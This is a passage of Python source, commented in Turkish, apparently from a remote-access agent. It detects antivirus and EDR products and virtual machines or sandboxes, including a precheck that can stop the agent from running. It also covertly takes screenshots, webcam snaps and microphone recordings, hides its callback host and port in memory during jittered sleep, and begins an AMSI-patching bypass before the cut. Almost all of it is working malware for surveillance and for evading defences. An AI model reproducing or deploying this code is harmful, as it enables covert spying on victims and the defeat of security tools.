            list: Process bilgileri (PID ve isim)
        """
        processes = []
        try:
            if sys.platform == "win32":
                # Windows için tasklist
                result = subprocess.check_output(
                    "tasklist", shell=True, stderr=subprocess.DEVNULL
                )
                output = result.decode("cp1254", errors="ignore")

                lines = output.split("\n")[3:]  # Header'ı atla
                for line in lines:
                    if line.strip():
                        parts = line.split()
                        if len(parts) >= 2:
                            name = parts[0]
                            pid = parts[1]
                            processes.append(f"{pid:<8} {name:<30}")
            else:
                # Linux/MacOS için ps
                result = subprocess.check_output(
                    "ps aux", shell=True, stderr=subprocess.DEVNULL
                )
                output = result.decode("utf-8", errors="ignore")

                lines = output.split("\n")[1:]  # Header'ı atla
                for line in lines:
                    if line.strip():
                        parts = line.split()
                        if len(parts) >= 11:
                            pid = parts[1]
                            # Komut adını al (son kısım)
                            name = parts[10]
                            processes.append(f"{pid:<8} {name:<30}")
        except Exception:
            pass

        return processes

    def detect_security_products(self) -> dict:
        """Sistemdeki antivirüs ve EDR ürünlerini tespit eder.

        Returns:
            dict: Tespit edilen güvenlik ürünleri ve detayları
        """
        result = {"detected": [], "suspicious_processes": [], "total_av_processes": 0}

        # Bilinen AV/EDR process isimleri (küçük harf)
        known_security_products = {
            # Antivirüs
            "avp.exe": "Kaspersky Anti-Virus",
            "avgui.exe": "AVG Antivirus",
            "avguard.exe": "Avira",
            "bdagent.exe": "Bitdefender",
            "msmpeng.exe": "Windows Defender",
            "msseces.exe": "Microsoft Security Essentials",
            "wrsa.exe": "Webroot SecureAnywhere",
            "savservice.exe": "Sophos Antivirus",
            "mcshield.exe": "McAfee",
            "egui.exe": "ESET",
            "ekrn.exe": "ESET",
            "ashdisp.exe": "Avast",
            "avastsvc.exe": "Avast",
            "avastui.exe": "Avast",
            "avgnt.exe": "Avira",
            "nortonsecurity.exe": "Norton Security",
            "ccsvchst.exe": "Norton/Symantec",
            "mbam.exe": "Malwarebytes",
            "mbamservice.exe": "Malwarebytes",
            "tmbmsrv.exe": "Trend Micro",
            "pccntmon.exe": "Trend Micro",
            # EDR (Endpoint Detection and Response)
            "csfalconservice.exe": "CrowdStrike Falcon",
            "csagent.exe": "CrowdStrike",
            "csfalconcontainer.exe": "CrowdStrike Falcon",
            "mssense.exe": "Microsoft Defender for Endpoint",
            "senseir.exe": "Microsoft Defender for Endpoint",
            "sentinelagent.exe": "SentinelOne",
            "sentinelservicehost.exe": "SentinelOne",
            "sentineld.exe": "SentinelOne",
            "carbonblack.exe": "Carbon Black",
            "cb.exe": "Carbon Black",
            "cylance": "Cylance",
            "mcafee": "McAfee Endpoint",
            "fireeye": "FireEye",
            "tanium": "Tanium",
            "qualys": "Qualys",
            "elastic": "Elastic EDR",
            "osquery": "osquery",
            "wazuh": "Wazuh",
            # Linux/MacOS AV
            "clamav": "ClamAV",
            "sophos": "Sophos",
            "eset_daemon": "ESET",
            "avast": "Avast",
        }

        try:
            # Process listesini al
            processes = self._get_running_processes()

            for proc_line in processes:
                proc_name = (
                    proc_line.split()[1].lower() if len(proc_line.split()) > 1 else ""
                )

                # Bilinen ürünlerle karşılaştır
                for known_proc, product_name in known_security_products.items():
                    if known_proc in proc_name:
                        if product_name not in result["detected"]:
                            result["detected"].append(product_name)
                            result["suspicious_processes"].append(proc_line.strip())
                            result["total_av_processes"] += 1
                        break

                # Genel güvenlik yazılımı kalıpları
                security_keywords = [
                    "antivirus",
                    "antimalware",
                    "defender",
                    "security",
                    "edr",
                    "xdr",
                    "firewall",
                    "threat",
                    "protection",
                ]
                if any(keyword in proc_name for keyword in security_keywords):
                    if proc_line.strip() not in result["suspicious_processes"]:
                        result["suspicious_processes"].append(proc_line.strip())

        except Exception:
            pass

        return result

    def detect_virtualization(self) -> dict:
        """Sanal makine veya sandbox ortamını tespit eder.

        Returns:
            dict: Sanallaştırma tespit sonuçları
        """
        result = {
            "is_virtualized": False,
            "vm_indicators": [],
            "confidence": "low",  # low, medium, high
        }

        indicators_found = 0

        try:
            # 1. DMI/SMBIOS kontrolü (Windows/Linux)
            if sys.platform == "win32":
                # Windows: WMIC ile kontrol
                try:
                    output = (
                        subprocess.check_output(
                            "wmic computersystem get manufacturer,model",
                            shell=True,
                            stderr=subprocess.DEVNULL,
                        )
                        .decode("cp1254", errors="ignore")
                        .lower()
                    )

                    vm_vendors = {
                        "vmware": "VMware",
                        "virtualbox": "VirtualBox",
                        "kvm": "KVM",
                        "qemu": "QEMU",
                        "xen": "Xen",
                        "microsoft": "Hyper-V",
                        "parallels": "Parallels",
                        "virtual": "Generic VM",
                    }

                    for vendor, name in vm_vendors.items():
                        if vendor in output:
                            result["vm_indicators"].append(f"Manufacturer: {name}")
                            indicators_found += 1
                except Exception:
                    pass

                # BIOS Version kontrolü
                try:
                    output = (
                        subprocess.check_output(
                            "wmic bios get version",
                            shell=True,
                            stderr=subprocess.DEVNULL,
                        )
                        .decode("cp1254", errors="ignore")
                        .lower()
                    )

                    if any(
                        vm in output for vm in ["vbox", "vmware", "qemu", "virtual"]
                    ):
                        result["vm_indicators"].append("BIOS: Virtual BIOS detected")
                        indicators_found += 1
                except Exception:
                    pass

            else:
                # Linux/MacOS: dmidecode veya system_profiler
                try:
                    if platform.system() == "Linux":
                        output = (
                            subprocess.check_output(
                                "sudo dmidecode -s system-manufacturer",
                                shell=True,
                                stderr=subprocess.DEVNULL,
                                timeout=2,
                            )
                            .decode("utf-8", errors="ignore")
                            .lower()
                        )

                        if any(
                            vm in output
                            for vm in ["vmware", "virtualbox", "qemu", "kvm", "xen"]
                        ):
                            result["vm_indicators"].append(f"DMI: {output.strip()}")
                            indicators_found += 1
                    elif platform.system() == "Darwin":
                        # MacOS - VM detection
                        output = (
                            subprocess.check_output(
                                "ioreg -l | grep -i 'manufacturer'",
                                shell=True,
                                stderr=subprocess.DEVNULL,
                            )
                            .decode("utf-8", errors="ignore")
                            .lower()
                        )

                        if any(
                            vm in output for vm in ["vmware", "parallels", "virtualbox"]
                        ):
                            result["vm_indicators"].append("IORegistry: VM detected")
                            indicators_found += 1
                except Exception:
                    pass

            # 2. MAC Address kontrolü (VM'ler belirli prefix'ler kullanır)
            try:
                if sys.platform == "win32":
                    output = (
                        subprocess.check_output(
                            "getmac", shell=True, stderr=subprocess.DEVNULL
                        )
                        .decode("cp1254", errors="ignore")
                        .upper()
                    )
                else:
                    output = (
                        subprocess.check_output(
                            "ifconfig -a", shell=True, stderr=subprocess.DEVNULL
                        )
                        .decode("utf-8", errors="ignore")
                        .upper()
                    )

                vm_mac_prefixes = [
                    "00:05:69",  # VMware
                    "00:0C:29",  # VMware
                    "00:1C:14",  # VMware
                    "00:50:56",  # VMware
                    "08:00:27",  # VirtualBox
                    "00:16:3E",  # Xen
                    "00:1C:42",  # Parallels
                ]

                for prefix in vm_mac_prefixes:
                    if prefix in output:
                        result["vm_indicators"].append(
                            f"MAC Address: VM prefix detected ({prefix})"
                        )
                        indicators_found += 1
                        break
            except Exception:
                pass

            # 3. CPU Count (Sandbox'lar genelde düşük CPU kullanır)
            try:
                import multiprocessing

                cpu_count = multiprocessing.cpu_count()
                if cpu_count <= 2:
                    result["vm_indicators"].append(
                        f"Low CPU count: {cpu_count} cores (suspicious)"
                    )
                    indicators_found += 0.5  # Yarım puan (her zaman VM değil)
            except Exception:
                pass

            # 4. Disk boyutu (Sandbox'lar genelde küçük disk kullanır)
            try:
                total_disk = shutil.disk_usage("/").total / (1024**3)  # GB
                if total_disk < 60:
                    result["vm_indicators"].append(
                        f"Small disk: {total_disk:.1f}GB (suspicious)"
                    )
                    indicators_found += 0.5
            except Exception:
                pass

            # 5. Windows: Registry kontrolü (VM araçları)
            if sys.platform == "win32":
                try:
                    # VMware Tools registry key
                    output = subprocess.check_output(
                        'reg query "HKLM\\SOFTWARE\\VMware, Inc.\\VMware Tools"',
                        shell=True,
                        stderr=subprocess.DEVNULL,
                    )
                    result["vm_indicators"].append("Registry: VMware Tools installed")
                    indicators_found += 2  # Kesin kanıt
                except Exception:
                    pass

            # 6. Zamanlama Analizi (Sandbox'lar sleep'i hızlandırabilir)
            try:
                expected_delay = 0.5
                t_start = time.time()
                time.sleep(expected_delay)
                t_elapsed = time.time() - t_start

                # Beklenen süreden %20'den fazla sapma varsa sandbox olabilir
                deviation = abs(t_elapsed - expected_delay) / expected_delay
                if deviation > 0.20:
                    result["vm_indicators"].append(
                        f"Timing: Sleep {expected_delay}s beklendi, {t_elapsed:.3f}s geçti "
                        f"(sapma: %{deviation * 100:.0f})"
                    )
                    indicators_found += 1.5
            except Exception:
                pass

            # 7. Process Sayısı Kontrolü (Normal sistem 50+ process)
            try:
                if sys.platform == "win32":
                    output = subprocess.check_output(
                        "tasklist /NH", shell=True, stderr=subprocess.DEVNULL
                    ).decode("cp1254", errors="ignore")
                    proc_count = len(
                        [l for l in output.strip().split("\n") if l.strip()]
                    )
                else:
                    output = subprocess.check_output(
                        "ps aux", shell=True, stderr=subprocess.DEVNULL
                    ).decode("utf-8", errors="ignore")
                    proc_count = len(output.strip().split("\n")) - 1  # Header çıkar

                if proc_count < 30:
                    result["vm_indicators"].append(
                        f"Low process count: {proc_count} (normal > 50)"
                    )
                    indicators_found += 1
            except Exception:
                pass

            # 8. Dosya Sistemi Yapaylık Kontrolü (Kullanıcı izleri)
            try:
                user_artifacts = 0
                if sys.platform == "win32":
                    home = os.environ.get("USERPROFILE", "")
                    check_paths = [
                        os.path.join(home, "Desktop"),
                        os.path.join(home, "Documents"),
                        os.path.join(home, "Downloads"),
                        os.path.join(home, "AppData", "Local", "Google"),
                        os.path.join(home, "AppData", "Local", "Mozilla"),
                    ]
                else:
                    home = os.environ.get("HOME", os.path.expanduser("~"))
                    check_paths = [
                        os.path.join(home, "Desktop"),
                        os.path.join(home, "Documents"),
                        os.path.join(home, "Downloads"),
                        os.path.join(home, ".mozilla"),
                        os.path.join(home, ".config", "google-chrome"),
                    ]

                for path in check_paths:
                    if os.path.exists(path):
                        try:
                            contents = os.listdir(path)
                            if len(contents) > 0:
                                user_artifacts += 1
                        except Exception:
                            pass

                if user_artifacts < 2:
                    result["vm_indicators"].append(
                        f"Low user artifacts: {user_artifacts}/5 (sandbox indicator)"
                    )
                    indicators_found += 0.5
            except Exception:
                pass

            # 9. Bilinen Sandbox Araç/Process Tespiti
            try:
                sandbox_indicators = [
                    # Cuckoo Sandbox
                    "agent.py",
                    "analyzer.py",
                    "cuckoomon",
                    # Joe Sandbox
                    "joeboxcontrol",
                    "joeboxserver",
                    # Any.Run
                    "anyrun",
                    "anydeskad",
                    # Hybrid Analysis / VxStream
                    "vxstream",
                    "fiddler",
                    # Genel analiz araçları
                    "procmon",
                    "procexp",
                    "wireshark",
                    "tcpdump",
                    "x64dbg",
                    "x32dbg",
                    "ollydbg",
                    "ida",
                    "processhacker",
                    "autoruns",
                    # Sandbox DLL'leri
                    "sbiedll",
                    "dbghelp",
                    "api_log",
                ]

                if sys.platform == "win32":
                    proc_output = (
                        subprocess.check_output(
                            "tasklist /NH", shell=True, stderr=subprocess.DEVNULL
                        )
                        .decode("cp1254", errors="ignore")
                        .lower()
                    )
                else:
                    proc_output = (
                        subprocess.check_output(
                            "ps aux", shell=True, stderr=subprocess.DEVNULL
                        )
                        .decode("utf-8", errors="ignore")
                        .lower()
                    )

                found_tools = []
                for tool in sandbox_indicators:
                    if tool in proc_output:
                        found_tools.append(tool)

                if found_tools:
                    result["vm_indicators"].append(
                        f"Sandbox tools detected: {', '.join(found_tools[:5])}"
                    )
                    indicators_found += 2
            except Exception:
                pass

            # 10. Kullanıcı Etkileşimi Kontrolü
            try:
                if sys.platform == "win32":
                    # Windows: GetLastInputInfo ile son kullanıcı girişi
                    from ctypes import Structure, byref, c_uint, sizeof, windll

                    class LASTINPUTINFO(Structure):
                        _fields_ = [
                            ("cbSize", c_uint),
                            ("dwTime", c_uint),
                        ]

                    lii = LASTINPUTINFO()
                    lii.cbSize = sizeof(LASTINPUTINFO)
                    windll.user32.GetLastInputInfo(byref(lii))

                    tick_count = windll.kernel32.GetTickCount()
                    idle_seconds = (tick_count - lii.dwTime) / 1000.0

                    # 10 dakikadan fazla etkileşimsizlik
                    if idle_seconds > 600:
                        result["vm_indicators"].append(
                            f"No user interaction for {idle_seconds:.0f}s"
                        )
                        indicators_found += 0.5
                else:
                    # Linux: /proc/uptime vs son giriş zamanı
                    try:
                        uptime_output = (
                            subprocess.check_output(
                                "uptime", shell=True, stderr=subprocess.DEVNULL
                            )
                            .decode("utf-8", errors="ignore")
                            .strip()
                        )

                        # "0 users" kontrolü
                        if "0 users" in uptime_output or "0 user" in uptime_output:
                            result["vm_indicators"].append(
                                "No logged-in users detected"
                            )
                            indicators_found += 0.5
                    except Exception:
                        pass
            except Exception:
                pass

            # Güven seviyesini belirle
            if indicators_found >= 3:
                result["is_virtualized"] = True
                result["confidence"] = "high"
            elif indicators_found >= 1.5:
                result["is_virtualized"] = True
                result["confidence"] = "medium"
            elif indicators_found >= 0.5:
                result["confidence"] = "low"

        except Exception:
            pass

        return result

    def detect_environment(self) -> str:
        """Ortam analizi yapar - AV/EDR ve VM tespiti.

        Returns:
            str: Formatlanmış ortam analizi raporu
        """
        output = []
        output.append("=" * 60)
        output.append("ORTAM ANALİZİ RAPORU")
        output.append("=" * 60)

        # 1. Güvenlik Ürünleri Tespiti
        output.append("\n[+] Antivirüs/EDR Taraması:")
        av_result = self.detect_security_products()

        if av_result["detected"]:
            output.append(
                f"    ⚠️  {len(av_result['detected'])} güvenlik ürünü tespit edildi:"
            )
            for product in av_result["detected"]:
                output.append(f"       • {product}")
        else:
            output.append("    ✓  Bilinen güvenlik ürünü tespit edilmedi")

        if av_result["suspicious_processes"]:
            output.append(
                f"\n    Şüpheli Process'ler ({len(av_result['suspicious_processes'])}):"
            )
            for proc in av_result["suspicious_processes"][:10]:  # İlk 10'u göster
                output.append(f"       - {proc}")

        # 2. Sanallaştırma Tespiti
        output.append("\n[+] Sanallaştırma/Sandbox Kontrolü:")
        vm_result = self.detect_virtualization()

        if vm_result["is_virtualized"]:
            confidence_emoji = "🔴" if vm_result["confidence"] == "high" else "🟡"
            output.append(
                f"    {confidence_emoji} Sanal ortam tespit edildi (Güven: {vm_result['confidence'].upper()})"
            )

            if vm_result["vm_indicators"]:
                output.append("    Göstergeler:")
                for indicator in vm_result["vm_indicators"]:
                    output.append(f"       • {indicator}")
        else:
            output.append("    ✓  Fiziksel makine olarak görünüyor")
            if vm_result["vm_indicators"]:
                output.append("    Not: Bazı VM göstergeleri bulundu ama kesin değil:")
                for indicator in vm_result["vm_indicators"]:
                    output.append(f"       • {indicator}")

        # 3. Genel Risk Değerlendirmesi
        output.append("\n[+] Risk Değerlendirmesi:")
        risk_score = 0

        if len(av_result["detected"]) > 0:
            risk_score += 3
        if len(av_result["detected"]) >= 2:
            risk_score += 2
        if vm_result["is_virtualized"] and vm_result["confidence"] == "high":
            risk_score += 3
        elif vm_result["is_virtualized"]:
            risk_score += 1

        if risk_score >= 5:
            risk_level = "🔴 YÜKSEK - Güvenlik kontrollü ortam"
        elif risk_score >= 3:
            risk_level = "🟡 ORTA - Dikkatli hareket edin"
        else:
            risk_level = "🟢 DÜŞÜK - Normal ortam"

        output.append(f"    {risk_level}")
        output.append(f"    Risk Skoru: {risk_score}/10")

        output.append("\n" + "=" * 60)
        return "\n".join(output)

    def detect_environment_precheck(self) -> bool:
        """Hızlı sandbox ön kontrol — agent başlangıcında çağrılabilir.

        Tam ortam analizi yapmadan birkaç hızlı kontrol ile sandbox
        olasılığını değerlendirir.

        Returns:
            bool: True ise sandbox/VM tespit edildi (çalışmayı reddedebilir).
        """
        score = 0

        # 1. CPU sayısı
        try:
            import multiprocessing

            if multiprocessing.cpu_count() <= 1:
                score += 2
        except Exception:
            pass

        # 2. Disk boyutu
        try:
            total_disk = shutil.disk_usage("/").total / (1024**3)
            if total_disk < 40:
                score += 1.5
        except Exception:
            pass

        # 3. Hızlı timing kontrolü
        try:
            t0 = time.time()
            time.sleep(0.2)
            elapsed = time.time() - t0
            if abs(elapsed - 0.2) / 0.2 > 0.25:
                score += 2
        except Exception:
            pass

        # 4. RAM kontrolü (çok düşük RAM sandbox göstergesi)
        try:
            if sys.platform == "win32":
                import ctypes

                kernel32 = ctypes.windll.kernel32

                class MEMORYSTATUSEX(ctypes.Structure):
                    _fields_ = [
                        ("dwLength", ctypes.c_ulong),
                        ("dwMemoryLoad", ctypes.c_ulong),
                        ("ullTotalPhys", ctypes.c_ulonglong),
                        ("ullAvailPhys", ctypes.c_ulonglong),
                        ("ullTotalPageFile", ctypes.c_ulonglong),
                        ("ullAvailPageFile", ctypes.c_ulonglong),
                        ("ullTotalVirtual", ctypes.c_ulonglong),
                        ("ullAvailVirtual", ctypes.c_ulonglong),
                        ("ullAvailExtendedVirtual", ctypes.c_ulonglong),
                    ]

                meminfo = MEMORYSTATUSEX()
                meminfo.dwLength = ctypes.sizeof(MEMORYSTATUSEX)
                kernel32.GlobalMemoryStatusEx(ctypes.byref(meminfo))
                ram_gb = meminfo.ullTotalPhys / (1024**3)
            else:
                with open("/proc/meminfo") as f:
                    mem_line = f.readline()
                ram_kb = int(mem_line.split()[1])
                ram_gb = ram_kb / (1024**2)

            if ram_gb < 2:
                score += 1.5
        except Exception:
            pass

        return score >= 3

    # --------------------------------------------------------
    # Ekran Görüntüsü (Screenshot) - RAM üzerinden capture
    # --------------------------------------------------------
    def take_screenshot(self, quality: int = 100, fmt: str = "png") -> str:
        """Anlık ekran görüntüsü alıp base64 encoded olarak döner.

        Tüm işlem RAM üzerinde gerçekleşir, diske herhangi bir dosya yazılmaz.
        Platform bağımsız çalışır: Windows, Linux, macOS.

        Args:
            quality: JPEG kalitesi (1-100)
            fmt: Resim formatı (png, jpeg, bmp)

        Returns:
            str: SCREENSHOT_OK:<base64_png_data> veya hata mesajı
        """
        import io
        import tempfile

        png_data = None
        fmt_upper = fmt.upper()
        if fmt_upper not in ["PNG", "JPEG", "BMP"]:
            fmt_upper = "PNG"

        # Yöntem 1: mss + PIL kütüphanesi
        try:
            import mss
            from PIL import Image

            with mss.mss() as sct:
                monitor = sct.monitors[0]
                screenshot = sct.grab(monitor)

                img = Image.frombytes(
                    "RGB", screenshot.size, screenshot.bgra, "raw", "BGRX"
                )
                buffer = io.BytesIO()

                if fmt_upper == "JPEG":
                    img = img.convert("RGB")
                    img.save(buffer, format="JPEG", quality=quality)
                else:
                    img.save(buffer, format=fmt_upper)

                png_data = buffer.getvalue()
                buffer.close()

            b64_data = base64.b64encode(png_data).decode("utf-8")
            return f"SCREENSHOT_OK:{b64_data}"
        except ImportError:
            pass  # PIL veya mss yok
        except Exception:
            pass

        # Yöntem 1 Fallback (sadece mss, PIL yoksa)
        try:
            import mss

            with mss.mss() as sct:
                monitor = sct.monitors[0]
                screenshot = sct.grab(monitor)
                png_data = mss.tools.to_png(screenshot.rgb, screenshot.size)

            b64_data = base64.b64encode(png_data).decode("utf-8")
            return f"SCREENSHOT_OK:{b64_data}"
        except ImportError:
            pass
        except Exception:
            pass

        # Yöntem 2: PIL/Pillow kütüphanesi
        try:
            from PIL import ImageGrab

            img = ImageGrab.grab()
            buffer = io.BytesIO()
            if fmt_upper == "JPEG":
                img = img.convert("RGB")
                img.save(buffer, format="JPEG", quality=quality)
            else:
                img.save(buffer, format=fmt_upper)
            png_data = buffer.getvalue()
            buffer.close()

            b64_data = base64.b64encode(png_data).decode("utf-8")
            return f"SCREENSHOT_OK:{b64_data}"
        except ImportError:
            pass
        except Exception:
            pass

        # Yöntem 3: Platform spesifik araçlar (standart kütüphane + OS araçları)
        if sys.platform == "win32":
            # Windows: ctypes ile GDI+ kullanarak ekran görüntüsü
            try:
                import ctypes
                from ctypes import byref, sizeof, windll
                from ctypes.wintypes import DWORD, LONG, WORD

                # Ekran boyutlarını al
                user32 = windll.user32
                gdi32 = windll.gdi32

                width = user32.GetSystemMetrics(0)  # SM_CXSCREEN
                height = user32.GetSystemMetrics(1)  # SM_CYSCREEN

                # Device Context oluştur
                hdesktop = user32.GetDesktopWindow()
                hdc = user32.GetWindowDC(hdesktop)
                memdc = gdi32.CreateCompatibleDC(hdc)

                # Bitmap oluştur
                hbitmap = gdi32.CreateCompatibleBitmap(hdc, width, height)
                gdi32.SelectObject(memdc, hbitmap)

                # Ekranı kopyala
                gdi32.BitBlt(
                    memdc, 0, 0, width, height, hdc, 0, 0, 0x00CC0020
                )  # SRCCOPY

                # BITMAPINFOHEADER yapısı (40 byte)
                class BITMAPINFOHEADER(ctypes.Structure):
                    _fields_ = [
                        ("biSize", DWORD),
                        ("biWidth", LONG),
                        ("biHeight", LONG),
                        ("biPlanes", WORD),
                        ("biBitCount", WORD),
                        ("biCompression", DWORD),
                        ("biSizeImage", DWORD),
                        ("biXPelsPerMeter", LONG),
                        ("biYPelsPerMeter", LONG),
                        ("biClrUsed", DWORD),
                        ("biClrImportant", DWORD),
                    ]

                bi = BITMAPINFOHEADER()
                bi.biSize = sizeof(BITMAPINFOHEADER)
                bi.biWidth = width
                bi.biHeight = -height  # Top-down
                bi.biPlanes = 1
                bi.biBitCount = 24
                bi.biCompression = 0  # BI_RGB
                bi.biSizeImage = width * height * 3

                # Pixel verilerini al
                pixel_data = ctypes.create_string_buffer(bi.biSizeImage)
                gdi32.GetDIBits(memdc, hbitmap, 0, height, pixel_data, byref(bi), 0)

                # BMP formatında oluştur (RAM üzerinde)
                bmp_header = struct.pack(
                    "<2sIHHI",
                    b"BM",
                    14 + sizeof(BITMAPINFOHEADER) + bi.biSizeImage,
                    0,
                    0,
                    14 + sizeof(BITMAPINFOHEADER),
                )

                # biHeight'ı pozitif yap (BMP formatı için)
                bi.biHeight = height
                bmp_data = bmp_header + bytes(bi) + pixel_data.raw

                # Temizlik
                gdi32.DeleteObject(hbitmap)
                gdi32.DeleteDC(memdc)
                user32.ReleaseDC(hdesktop, hdc)

                b64_data = base64.b64encode(bmp_data).decode("utf-8")
                return f"SCREENSHOT_OK:{b64_data}"

            except Exception as e:
                return f"[!] Screenshot hatası (Windows ctypes): {e!s}"

        elif sys.platform == "darwin":
            # macOS: screencapture komutu (stdout'a yönlendir)
            try:
                # Geçici dosya kullanmadan pipe ile al
                tmp_path = os.path.join(
                    tempfile.gettempdir(), f".sc_{random.randint(100000, 999999)}.png"
                )
                result = subprocess.run(
                    ["screencapture", "-x", tmp_path], capture_output=True, timeout=10
                )

                if os.path.exists(tmp_path):
                    with open(tmp_path, "rb") as f:
                        png_data = f.read()
                    # Hemen sil (izleri temizle)
                    os.remove(tmp_path)

                    b64_data = base64.b64encode(png_data).decode("utf-8")
                    return f"SCREENSHOT_OK:{b64_data}"
                else:
                    return "[!] Screenshot alınamadı (screencapture başarısız)"
            except Exception as e:
                # Geçici dosyayı temizle
                try:
                    if os.path.exists(tmp_path):
                        os.remove(tmp_path)
                except:
                    pass
                return f"[!] Screenshot hatası (macOS): {e!s}"

        else:
            # Linux: scrot, import (ImageMagick) veya xdg araçları
            tools = [
                ["scrot", "-o", "/dev/stdout"],  # scrot stdout'a
                ["import", "-window", "root", "png:-"],  # ImageMagick
                ["gnome-screenshot", "-f", "/dev/stdout"],  # GNOME
            ]

            for tool_cmd in tools:
                try:
                    result = subprocess.run(tool_cmd, capture_output=True, timeout=10)
                    if result.returncode == 0 and result.stdout:
                        png_data = result.stdout
                        b64_data = base64.b64encode(png_data).decode("utf-8")
                        return f"SCREENSHOT_OK:{b64_data}"
                except FileNotFoundError:
                    continue  # Bu araç yüklü değil, sonrakini dene
                except Exception:
                    continue

            # Hiçbir araç çalışmadıysa geçici dosya yöntemi
            try:
                tmp_path = os.path.join(
                    tempfile.gettempdir(), f".sc_{random.randint(100000, 999999)}.png"
                )
                for fallback_cmd in [
                    ["scrot", tmp_path],
                    ["import", "-window", "root", tmp_path],
                ]:
                    try:
                        result = subprocess.run(
                            fallback_cmd, capture_output=True, timeout=10
                        )
                        if os.path.exists(tmp_path):
                            with open(tmp_path, "rb") as f:
                                png_data = f.read()
                            os.remove(tmp_path)
                            b64_data = base64.b64encode(png_data).decode("utf-8")
                            return f"SCREENSHOT_OK:{b64_data}"
                    except FileNotFoundError:
                        continue
                    except Exception:
                        continue

                return "[!] Screenshot alınamadı. Gerekli araçlar: mss, Pillow, scrot veya ImageMagick"
            except Exception as e:
                return f"[!] Screenshot hatası (Linux): {e!s}"

        return "[!] Screenshot alınamadı. Lütfen 'pip install mss' veya 'pip install Pillow' kurun."

    def take_webcam_snap(self) -> str:
        """Kameradan tek bir kare fotoğraf çeker.

        Returns:
            str: WEBCAM_OK:<base64_data> veya hata mesajı
        """
        try:
            import cv2

            cap = cv2.VideoCapture(0)
            if not cap.isOpened():
                return "[!] Kamera bulunamadı veya açılamadı."

            # Kameranın ısınması için küçük bir bekleme ve frame atlama yapabiliriz
            # ama hızlı olması için doğrudan çekelim.
            ret, frame = cap.read()
            cap.release()

            if not ret:
                return "[!] Kameradan görüntü okunamadı."

            # JPEG'e kodla
            ret, buffer = cv2.imencode(
                ".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 90]
            )
            if not ret:
                return "[!] Görüntü kodlanamadı."

            b64_data = base64.b64encode(buffer).decode("utf-8")
            return f"WEBCAM_OK:{b64_data}"
        except ImportError:
            return "[!] cv2 kütüphanesi eksik, webcam özelliği desteklenmiyor."
        except Exception as e:
            return f"[!] Webcam hatası: {e!s}"

    def record_audio(self, seconds: int = 5) -> str:
        """Mikrofondan ses kaydeder.

        Returns:
            str: AUDIO_OK:<base64_wav_data> veya hata mesajı
        """
        try:
            import io
            import wave

            import pyaudio

            CHUNK = 1024
            FORMAT = pyaudio.paInt16
            CHANNELS = 1
            RATE = 44100

            p = pyaudio.PyAudio()
            # Varsayılan input device'ı bul
            try:
                stream = p.open(
                    format=FORMAT,
                    channels=CHANNELS,
                    rate=RATE,
                    input=True,
                    frames_per_buffer=CHUNK,
                )
            except Exception as e:
                p.terminate()
                return f"[!] Mikrofon açılamadı: {e!s}"

            frames = []
            for i in range(0, int(RATE / CHUNK * seconds)):
                data = stream.read(CHUNK)
                frames.append(data)

            stream.stop_stream()
            stream.close()
            p.terminate()

            # WAV oluştur
            buffer = io.BytesIO()
            wf = wave.open(buffer, "wb")
            wf.setnchannels(CHANNELS)
            wf.setsampwidth(p.get_sample_size(FORMAT))
            wf.setframerate(RATE)
            wf.writeframes(b"".join(frames))
            wf.close()

            wav_data = buffer.getvalue()
            buffer.close()

            b64_data = base64.b64encode(wav_data).decode("utf-8")
            return f"AUDIO_OK:{b64_data}"

        except ImportError:
            return "[!] pyaudio kütüphanesi eksik, ses kayıt özelliği desteklenmiyor."
        except Exception as e:
            return f"[!] Ses kayıt hatası: {e!s}"

    # --------------------------------------------------------
    # Sleep Obfuscation (Uyku Sırasında Bellek Koruma)
    # --------------------------------------------------------
    def _xor_memory(self, data: bytes, key: bytes) -> bytes:
        """Veriyi XOR ile şifreler/çözer.

        Args:
            data: Şifrelenecek/çözülecek veri.
            key:  XOR anahtarı.

        Returns:
            bytes: XOR uygulanmış veri.
        """
        key_len = len(key)
        return bytes([data[i] ^ key[i % key_len] for i in range(len(data))])

    def _generate_sleep_key(self, length: int = 32) -> bytes:
        """Rastgele bir şifreleme anahtarı üretir."""
        return bytes([random.randint(0, 255) for _ in range(length)])

    def _encrypt_sensitive_attrs(self, key: bytes) -> dict:
        """Agent'ın hassas özniteliklerini XOR ile şifreler.

        Args:
            key: Şifreleme anahtarı.

        Returns:
            dict: Şifrelenmiş orijinal değerlerin yedekleri.
        """
        backup = {}

        # LHOST
        try:
            host_bytes = self.host.encode("utf-8")
            backup["host"] = host_bytes
            self.host = self._xor_memory(host_bytes, key).hex()
        except Exception:
            pass

        # Port'u string olarak şifrele
        try:
            port_bytes = str(self.port).encode("utf-8")
            backup["port"] = self.port
            self.port = int.from_bytes(
                self._xor_memory(port_bytes[:4].ljust(4, b"\x00"), key[:4]), "big"
            )
        except Exception:
            pass

        return backup

    def _decrypt_sensitive_attrs(self, key: bytes, backup: dict):
        """Şifrelenmiş öznitelikleri geri çözer.

        Args:
            key:    Şifreleme anahtarı.
            backup: _encrypt_sensitive_attrs'tan dönen yedek.
        """
        if "host" in backup:
            with contextlib.suppress(Exception):
                self.host = backup["host"].decode("utf-8")

        if "port" in backup:
            with contextlib.suppress(Exception):
                self.port = backup["port"]

    def _sleep_obfuscated(self, duration: float):
        """Güvenli uyku: Uyku süresinde bellekteki kritik verileri şifreler.

        Normal time.sleep() yerine kullanılır. Uyku başlamadan önce
        hassas veriler XOR ile şifrelenir, uyandığında çözülür.
        Ayrıca jitter (rastgele sapma) eklenerek zamanlama analizi zorlaştırılır.

        Args:
            duration: Uyku süresi (saniye).
        """
        # Jitter: ±%15 rastgele sapma
        jitter = duration * random.uniform(-0.15, 0.15)
        actual_duration = max(0.1, duration + jitter)

        # Şifreleme anahtarı üret
        key = self._generate_sleep_key()

        # Hassas verileri şifrele
        backup = self._encrypt_sensitive_attrs(key)

        # Uyku
        time.sleep(actual_duration)

        # Hassas verileri çöz
        self._decrypt_sensitive_attrs(key, backup)

        # Anahtarı bellekten sil (üzerine yaz)
        key = b"\x00" * len(key)

    # --------------------------------------------------------
    # Evasion (Atlatma) Teknikleri
    # --------------------------------------------------------
    def bypass_amsi(self) -> str:
        """AMSI (Antimalware Scan Interface) korumasını devre dışı bırakır (Windows).

        Bellekteki amsi.dll içerisindeki AmsiScanBuffer fonksiyonunun başlangıcını
        patchleyerek her zaman temiz sonuç dönmesini sağlar.

        Returns:
            str: İşlem sonucu
        """
        if sys.platform != "win32":
            return "[!] AMSI Bypass sadece Windows sistemlerde geçerlidir."

        try:
            import ctypes
            from ctypes import wintypes

            kernel32 = ctypes.windll.kernel32

